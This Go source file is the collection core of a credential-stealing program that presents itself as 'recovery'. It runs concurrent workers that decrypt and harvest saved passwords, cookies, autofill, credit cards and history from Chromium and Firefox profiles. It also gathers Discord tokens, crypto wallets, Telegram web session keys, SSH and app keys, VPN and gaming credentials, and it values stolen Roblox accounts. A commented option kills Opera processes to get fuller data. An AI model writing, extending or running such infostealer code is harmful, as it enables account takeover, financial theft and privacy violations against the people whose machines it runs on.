package recovery

import (
	"context"
	"encoding/json"
	"fmt"
	"strconv"
	"strings" //add back if youre enabling the opera process killing
	"sync"

	"recovery/recovery/browser"
	"recovery/recovery/chromium"
	"recovery/recovery/crypto"
	"recovery/recovery/discord"
	"recovery/recovery/firefox"
	"recovery/recovery/platform"
	"recovery/recovery/roblox"
	"recovery/recovery/scanner"
	"recovery/recovery/types"
)

func mergeInto(dst, src *types.CollectionResult) {
	dst.Passwords = append(dst.Passwords, src.Passwords...)
	dst.Cookies = append(dst.Cookies, src.Cookies...)
	dst.LocalStore = append(dst.LocalStore, src.LocalStore...)
	dst.Autofill = append(dst.Autofill, src.Autofill...)
	dst.History = append(dst.History, src.History...)
	dst.Bookmarks = append(dst.Bookmarks, src.Bookmarks...)
	dst.CreditCards = append(dst.CreditCards, src.CreditCards...)
	dst.DiscordTokens = append(dst.DiscordTokens, src.DiscordTokens...)
	dst.Files = append(dst.Files, src.Files...)
	dst.Wallets = append(dst.Wallets, src.Wallets...)
	dst.Telegram = append(dst.Telegram, src.Telegram...)
	dst.Keys = append(dst.Keys, src.Keys...)
	dst.AppCredentials = append(dst.AppCredentials, src.AppCredentials...)
	dst.Roblox = append(dst.Roblox, src.Roblox...)
	dst.Programs = append(dst.Programs, src.Programs...)
	if src.Gaming != nil {
		dst.Gaming = src.Gaming
	}
	if src.VPNs != nil {
		dst.VPNs = src.VPNs
	}
	dst.Errors = append(dst.Errors, src.Errors...)
}

func Collect(ctx context.Context, opts types.CollectOptions, partialFn func(*types.CollectionResult)) (*types.CollectionResult, error) {
	result := &types.CollectionResult{}

	platform.ResetHandleCache()
	defer platform.ResetHandleCache()

	var (
		mu         sync.Mutex
		wg         sync.WaitGroup
		robloxSeen = make(map[int64]bool)
	)

	robloxSeenFn := func(uid int64) bool {
		mu.Lock()
		defer mu.Unlock()
		if robloxSeen[uid] {
			return true
		}
		robloxSeen[uid] = true
		return false
	}

	launchScans(opts, result, partialFn, &wg, &mu)

	platformSetupCollect()
	defer platformTeardownCollect()

	needsBrowserData := opts.Passwords || opts.Cookies || opts.LocalStore || opts.Autofill ||
		opts.History || opts.Bookmarks || opts.CreditCards

	type job struct {
		cfg        types.BrowserConfig
		keys       *types.ResolvedKeys
		profile    types.ProfileInfo
		pids       []uint32
		robloxSeen func(int64) bool
	}

	jobCh := make(chan job, 64)

	const workers = 4
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			defer recoverErrors("browser profile extraction", &result.Errors, &mu)
			for j := range jobCh {
				select {
				case <-ctx.Done():
					return
				default:
				}
				func() {
					defer recoverErrors(fmt.Sprintf("%s/%s extraction", j.cfg.Name, j.profile.Name), &result.Errors, &mu)
					partial := extractProfileData(ctx, j.cfg, j.keys, j.profile, j.pids, j.robloxSeen, opts)
					mu.Lock()
					mergeInto(result, partial)
					mu.Unlock()
					if partialFn != nil && (len(partial.Passwords) > 0 || len(partial.Cookies) > 0 || len(partial.LocalStore) > 0 ||
						len(partial.Autofill) > 0 || len(partial.History) > 0 ||
						len(partial.Bookmarks) > 0 || len(partial.CreditCards) > 0 ||
						len(partial.Roblox) > 0) {
						partialFn(partial)
					}
				}()
			}
		}()
	}

	if needsBrowserData {
		const keyWorkers = 3
		sem := make(chan struct{}, keyWorkers)
		var keyWg sync.WaitGroup
		for _, cfg := range browser.Browsers {

			//ENABLE IF ITS NOT LOGGING FULL DATA
			//if strings.Contains(strings.ToLower(cfg.Name), "opera") {
			//operaPIDs, _ := platform.FindProcesses("opera.exe")
			//if len(operaPIDs) > 0 {
			//browser.KillOperaPIDs(operaPIDs)
			//}
			//}

			profiles := browser.FindProfileDirs(cfg)
			if len(profiles) == 0 {
				continue
			}
			keyWg.Add(1)
			go func(cfg types.BrowserConfig, profiles []types.ProfileInfo) {
				defer keyWg.Done()
				sem <- struct{}{}
				defer func() { <-sem }()

				logf("resolving keys for %s (%d profiles)", cfg.Name, len(profiles))
				keys, err := crypto.ResolveKeys(cfg)
				if err != nil {
					logf("%s key resolution failed: %v", cfg.Name, err)
					keys = &types.ResolvedKeys{}
					mu.Lock()
					result.Errors = append(result.Errors, fmt.Sprintf("%s key resolution: %v", cfg.Name, err))
					mu.Unlock()
				}
				pids, _ := platform.FindProcesses(cfg.ProcessName)

				for _, p := range profiles {
					select {
					case jobCh <- job{cfg, keys, p, pids, robloxSeenFn}:
					case <-ctx.Done():
						logf("collection deadline reached; stopping job producer for %s", cfg.Name)
						return
					}
				}
			}(cfg, profiles)
		}

		go func() {
			keyWg.Wait()
			close(jobCh)
		}()
	} else {
		close(jobCh)
	}

	wg.Wait()

	if err := ctx.Err(); err != nil {
		note := fmt.Sprintf("collection interrupted (%v); results may be incomplete", err)
		result.Errors = append(result.Errors, note)
		logf("%s", note)
	}

	return result, nil
}

func launchScans(opts types.CollectOptions, result *types.CollectionResult, partialFn func(*types.CollectionResult), wg *sync.WaitGroup, mu *sync.Mutex) {

	if opts.Discord {
		wg.Add(1)
		go func() {
			defer wg.Done()
			defer recoverErrors("discord token extraction", &result.Errors, mu)
			tokens := discord.ExtractTokens()
			if len(tokens) > 0 {
				mu.Lock()
				result.DiscordTokens = append(result.DiscordTokens, tokens...)
				mu.Unlock()
				if partialFn != nil {
					partialFn(&types.CollectionResult{DiscordTokens: tokens})
				}
			}
		}()
	}

	if opts.Files {
		wg.Add(1)
		go func() {
			defer wg.Done()
			defer recoverErrors("file scan", &result.Errors, mu)
			files := scanner.ScanFiles()
			if len(files) > 0 {
				mu.Lock()
				result.Files = append(result.Files, files...)
				mu.Unlock()
				if partialFn != nil {
					partialFn(&types.CollectionResult{Files: files})
				}
			}
		}()
	}

	if opts.Programs {
		wg.Add(1)
		go func() {
			defer wg.Done()
			defer recoverErrors("program scan", &result.Errors, mu)

			programList := scanner.ScanPrograms()
			if len(programList) > 0 {
				mu.Lock()
				result.Programs = append(result.Programs, programList...)
				mu.Unlock()

				if partialFn != nil {
					partialFn(&types.CollectionResult{Programs: programList})
				}
			}
		}()
	}

	if opts.Wallets {
		wg.Add(1)
		go func() {
			defer wg.Done()
			defer recoverErrors("wallet scan", &result.Errors, mu)
			wallets := scanner.ScanWallets()
			if len(wallets) > 0 {
				mu.Lock()
				result.Wallets = append(result.Wallets, wallets...)
				mu.Unlock()
				if partialFn != nil {
					partialFn(&types.CollectionResult{Wallets: wallets})
				}
			}
		}()
	}

	if opts.Telegram {
		wg.Add(1)
		go func() {
			defer wg.Done()
			defer recoverErrors("telegram scan", &result.Errors, mu)
			sessions := scanner.ScanTelegram()
			if len(sessions) > 0 {
				mu.Lock()
				result.Telegram = append(result.Telegram, sessions...)
				mu.Unlock()
				if partialFn != nil {
					partialFn(&types.CollectionResult{Telegram: sessions})
				}
			}
		}()
	}

	if opts.Keys {
		wg.Add(1)
		go func() {
			defer wg.Done()
			defer recoverErrors("key scan", &result.Errors, mu)
			keys := scanner.ScanKeys()
			if len(keys) > 0 {
				mu.Lock()
				result.Keys = append(result.Keys, keys...)
				mu.Unlock()
				if partialFn != nil {
					partialFn(&types.CollectionResult{Keys: keys})
				}
			}
		}()
	}

	if opts.Apps {
		wg.Add(1)
		go func() {
			defer wg.Done()
			defer recoverErrors("app credentials scan", &result.Errors, mu)
			apps := scanner.ScanApps()
			if len(apps) > 0 {
				mu.Lock()
				result.AppCredentials = append(result.AppCredentials, apps...)
				mu.Unlock()
				if partialFn != nil {
					partialFn(&types.CollectionResult{AppCredentials: apps})
				}
			}
		}()
	}

	if opts.Gaming {
		wg.Add(1)
		go func() {
			defer wg.Done()
			defer recoverErrors("gaming scan", &result.Errors, mu)
			gaming := ScanGaming()
			if gaming != nil {
				mu.Lock()
				result.Gaming = gaming
				mu.Unlock()
				if partialFn != nil {
					partialFn(&types.CollectionResult{Gaming: gaming})
				}
			}
		}()
	}

	if opts.VPNs {
		wg.Add(1)
		go func() {
			defer wg.Done()
			defer recoverErrors("vpn scan", &result.Errors, mu)
			vpns := ScanVPNs()
			if vpns != nil {
				mu.Lock()
				result.VPNs = vpns
				mu.Unlock()
				if partialFn != nil {
					partialFn(&types.CollectionResult{VPNs: vpns})
				}
			}
		}()
	}
}

func FindTokenFromLocalStore(
	entries []types.LocalStoreResult,
) ([]types.LocalStoreResult, bool) {
	logf("FindTokenFromLocalStore CALLED: entries=%d", len(entries))

	var results []types.LocalStoreResult

	for _, entry := range entries {
		origin := strings.TrimRight(entry.Origin, "\x00")
		if strings.Contains(origin, "discord.com") &&
			entry.Key == "token" {
			logf("Matching entry found")
			entry.Value = strings.Trim(entry.Value, `"`)
			results = append(results, entry)
		}
	}

	logf("FindTokenFromLocalStore finished: matches=%d", len(results))
	return results, len(results) > 0
}

type telegramdata struct {
	DCID int         `json:"dcID"`
	ID json.Number `json:"id"`
}

func readtelegramdata(entries []types.LocalStoreResult) (telegramdata, bool) {
	var td telegramdata

	for _, entry := range entries {
		origin := strings.TrimRight(entry.Origin, "\x00")

		if !strings.Contains(origin, "web.telegram.org") || entry.Key != "user_auth" {
			continue
		}

		if err := json.Unmarshal([]byte(entry.Value), &td); err != nil {
			logf("bad user_auth JSON: %v", err)
			continue
		}

		return td, true
	}

	return td, false
}

// dcid puller and value
func FindDCIDFromLocalStore(entries []types.LocalStoreResult) ([]types.LocalStoreResult, bool) {
	logf("FindDCIDFromLocalStore CALLED: entries=%d", len(entries))

	td, ok := readtelegramdata(entries)
	if !ok {
		logf("no user_auth entry found")
		return nil, false
	}

	wantKey := fmt.Sprintf("dc%d_auth_key", td.DCID)
	logf("looking for key=%s", wantKey)

	var results []types.LocalStoreResult
	for _, entry := range entries {
		origin := strings.TrimRight(entry.Origin, "\x00")

		if strings.Contains(origin, "web.telegram.org") && entry.Key == wantKey {
			logf("Matching entry found")
			entry.Value = strings.Trim(entry.Value, `"`)
			results = append(results, entry)
		}
	}

	logf("FindDCIDFromLocalStore finished: matches=%d", len(results))
	return results, len(results) > 0
}

// account id puller
func FindAccountIDFromLocalStore(entries []types.LocalStoreResult) ([]types.LocalStoreResult, bool) {
	logf("FindAccountIDFromLocalStore CALLED: entries=%d", len(entries))

	td, ok := readtelegramdata(entries)
	if !ok {
		logf("no user_auth entry found")
		return nil, false
	}

	result := types.LocalStoreResult{
		Key:   "id",
		Value: td.ID.String(),
	}

	logf("FindAccountIDFromLocalStore finished: id=%s", result.Value)
	return []types.LocalStoreResult{result}, true
}

// kz version puller
func FindKZVersionFromLocalStore(entries []types.LocalStoreResult) ([]types.LocalStoreResult, bool) {
	logf("FindKZVersionFromLocalStore CALLED: entries=%d", len(entries))

	var results []types.LocalStoreResult

	for _, entry := range entries {
		origin := strings.TrimRight(entry.Origin, "\x00")

		if strings.Contains(origin, "web.telegram.org") && entry.Key == "kz_version" {
			logf("Matching entry found")
			entry.Value = strings.Trim(entry.Value, `"`)
			results = append(results, entry)
		}
	}

	logf("FindKZVersionFromLocalStore finished: matches=%d", len(results))
	return results, len(results) > 0
}

func extractProfileData(ctx context.Context, cfg types.BrowserConfig, keys *types.ResolvedKeys, profile types.ProfileInfo, pids []uint32, robloxSeen func(int64) bool, opts types.CollectOptions) *types.CollectionResult {
	partial := &types.CollectionResult{}
	var (
		wg   sync.WaitGroup
		eMu  sync.Mutex
		errs []string
	)
	label := fmt.Sprintf("%s/%s", cfg.Name, profile.Name)

	if cfg.IsFirefox {
		if opts.Passwords {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" password extraction", &errs, &eMu)
				partial.Passwords = firefox.ExtractPasswords(profile, cfg, pids)
			}()
		}
		if opts.Cookies {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" cookie extraction", &errs, &eMu)
				partial.Cookies = firefox.ExtractCookies(profile, cfg)
			}()
		}
		if opts.LocalStore {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" localstorage extraction", &errs, &eMu)
				partial.LocalStore = firefox.ExtractLocalStore(profile, cfg)
			}()
		}
		if opts.Autofill {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" autofill extraction", &errs, &eMu)
				partial.Autofill = firefox.ExtractAutofill(profile, cfg, pids)
			}()
		}
		if opts.History {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" history extraction", &errs, &eMu)
				partial.History = firefox.ExtractHistory(profile, cfg)
			}()
		}
		if opts.Bookmarks {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" bookmark extraction", &errs, &eMu)
				partial.Bookmarks = firefox.ExtractBookmarks(profile, cfg)
			}()
		}
		wg.Wait()
	} else {
		if opts.Passwords {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" password extraction", &errs, &eMu)
				partial.Passwords = chromium.ExtractPasswords(profile, cfg, keys, pids)
			}()
		}
		if opts.Cookies {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" cookie extraction", &errs, &eMu)
				partial.Cookies = chromium.ExtractCookies(profile, cfg, keys, pids)
			}()
		}
		if opts.LocalStore {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" localstorage extraction", &errs, &eMu)
				partial.LocalStore = chromium.ExtractLocalStore(profile, cfg, keys, pids)
			}()
		}
		if opts.Autofill {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" autofill extraction", &errs, &eMu)
				partial.Autofill = chromium.ExtractAutofill(profile, cfg, pids)
			}()
		}
		if opts.History {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" history extraction", &errs, &eMu)
				partial.History = chromium.ExtractHistory(profile, cfg, pids)
			}()
		}
		if opts.Bookmarks {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" bookmark extraction", &errs, &eMu)
				partial.Bookmarks = chromium.ExtractBookmarks(profile, cfg)
			}()
		}
		if opts.CreditCards {
			wg.Add(1)
			go func() {
				defer wg.Done()
				defer recoverErrors(label+" credit card extraction", &errs, &eMu)
				partial.CreditCards = chromium.ExtractCreditCards(profile, cfg, keys, pids)
			}()
		}
		wg.Wait()
	}

	logf("[DEBUG] LocalStore enabled=%t entries=%d",
		opts.LocalStore, len(partial.LocalStore))

	if opts.LocalStore && len(partial.LocalStore) > 0 {
		results, found := FindTokenFromLocalStore(partial.LocalStore)

		if found {
			logf("Local-store filter: found=%t count=%d",
				found, len(results))

			for _, entry := range results {
				partial.DiscordTokens = append(
					partial.DiscordTokens,
					types.DiscordTokenResult{
						Token:  entry.Value,
						Source: entry.Browser,
					},
				)
			}

			logf("Local-store conversion: added=%d total_discord_tokens=%d",
				len(results), len(partial.DiscordTokens))
		}
	}

	if opts.LocalStore && len(partial.LocalStore) > 0 {
		dcIDResults, dcIDFound := FindDCIDFromLocalStore(partial.LocalStore)
		accountIDResults, accountIDFound := FindAccountIDFromLocalStore(partial.LocalStore)
		kzResults, kzFound := FindKZVersionFromLocalStore(partial.LocalStore)

		if kzFound {
			logf("LocalStore filter: dcID=%t accountID=%t kz=%t count=%d",
				dcIDFound, accountIDFound, kzFound, len(kzResults))

			// vz_version -> Path
			for i, entry := range kzResults {
				result := types.TelegramResult{
					Path: entry.Value,
				}

				// AccountID -> Size
				if i < len(accountIDResults) {
					n, err := strconv.ParseInt(accountIDResults[i].Value, 10, 64)
					if err != nil {
						logf("Account ID value is not a number: %v", err)
					} else {
						result.Size = n
					}
				}

				// DCID -> Account
				if i < len(dcIDResults) {
					result.Account = dcIDResults[i].Value
				}

				partial.Telegram = append(partial.Telegram, result)
			}

			logf("LocalStore conversion: added=%d total_telegram=%d",
				len(kzResults), len(partial.Telegram))
		}
	}

	if opts.Cookies && len(partial.Cookies) > 0 {
		if uid, tracker, rosec, ok := roblox.FindRBXUID(partial.Cookies); ok {
			if acc := roblox.Enrich(ctx, uid, tracker, rosec, cfg.Name, profile.Name, robloxSeen); acc != nil {
				partial.Roblox = append(partial.Roblox, *acc)
				logf("roblox: %s (uid=%d) rap=%d value=%d from %s/%s",
					acc.Username, acc.UserID, acc.RAP, acc.RolimonsValue, cfg.Name, profile.Name)
			}
		}
	}

	partial.Errors = errs
	return partial
}
